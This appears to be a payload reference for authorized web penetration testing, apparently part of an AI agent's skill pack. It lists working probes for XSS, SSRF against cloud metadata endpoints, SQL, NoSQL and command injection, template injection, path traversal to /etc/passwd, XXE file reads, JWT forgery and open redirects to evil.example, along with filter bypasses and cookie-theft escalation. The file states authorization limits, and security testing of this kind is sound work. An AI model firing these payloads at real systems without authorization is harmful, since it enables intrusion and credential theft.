# Payload and bypass reference

For an authorized target only (`SKILL.md` §2.8). These are standard, publicly documented **probes** — the smallest input that detects a class or proves it minimally. Use the least-impact proof that convinces: a reflected marker, a boolean/time difference, one out-of-band callback, one record you should not see. Never a reverse shell, data destruction, bulk exfiltration, or anything that degrades the service. Classes and proof discipline are in `offensive-web.md` / `offensive-specialized.md`; scoring and write-up in `offensive-triage.md`.

## XSS

```
"><svg onload=alert(document.domain)>      # context-break probe
'"><img src=x onerror=alert(1)>            # attribute/HTML
javascript:alert(1)                         # href/src sink
{{constructor.constructor('alert(1)')()}}   # client-side template sink
```
To prove impact, escalate a confirmed reflection to reading `document.cookie` / a CSRF token in your own test session, or performing an action as the victim — not a bare `alert`. If a CSP is present, note what it blocks; a reflection that cannot execute is not XSS.

## SSRF

```
http://169.254.169.254/latest/meta-data/                 # AWS IMDS (add IMDSv2 token if required)
http://metadata.google.internal/computeMetadata/v1/       # GCP (needs Metadata-Flavor: Google)
http://169.254.169.254/metadata/instance?api-version=...  # Azure (needs Metadata: true)
http://127.0.0.1:<port>/  http://localhost/  http://[::1]/ # internal services
```
Filter bypasses to try: decimal/octal/hex IP (`http://2130706433/`), `0.0.0.0`, a domain that resolves to an internal IP, an open redirect that lands internal, and a redirect the fetcher follows after an allowlisted first URL. Prove it by returning the internal/metadata **response body**, not just a DNS ping.

## SQL injection (detection, read-only)

```
'           -- error-based probe
' OR '1'='1 -- / 1 AND 1=1  vs  1 AND 1=2   # boolean difference
' AND SLEEP(5)-- (MySQL)  pg_sleep(5) (Postgres)  WAITFOR DELAY '0:0:5' (MSSQL)
```
Fingerprint the DBMS first. Prove with one row of data you should not be able to read, or a reliable time delay — do not dump tables or write.

## NoSQL injection

```
{"username":"admin","password":{"$ne":null}}    # operator auth bypass
{"q":{"$regex":"^a"}}                            # inference
```

## Command injection

```
; id    | id    $(id)    `id`    %0aid       # separators; use a harmless command
<marker>.<your-oob-domain>                     # out-of-band confirmation
```

## SSTI

```
{{7*7}}   ${7*7}   #{7*7}   {7*7}   <%= 7*7 %>   # 49 confirms evaluation; engine tells you which
```

## Path traversal

```
../../../../etc/passwd        ..%2f..%2f       ....//....//      %c0%ae%c0%ae/    # encodings
```

## XXE

```
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]> <r>&x;</r>   # local read
# or an external DTD to an OOB host for blind confirmation
```

## JWT

```
alg:none            # strip signature, set header alg to none/None/NONE
RS256 -> HS256      # sign with the server's PUBLIC key as the HMAC secret
```
Prove with a token the server accepts for a different or higher-privileged user.

## Open redirect (for OAuth chaining)

```
?next=//evil.example       ?url=https:evil.example      ?redirect=/\evil.example
```
Worth reporting only chained to token/code theft (`offensive-chaining.md`).

## Rate-limit / credential notes

Password spraying and OTP brute force are recognized techniques **only** under explicit program permission, against accounts you control or the program allows, with lockout risk understood — never against real users, never as a denial-of-service, and never with breached-credential lists against third parties. Prefer proving the *absence of a control* (e.g. 100 OTP attempts all return 200) over actually guessing a live secret.
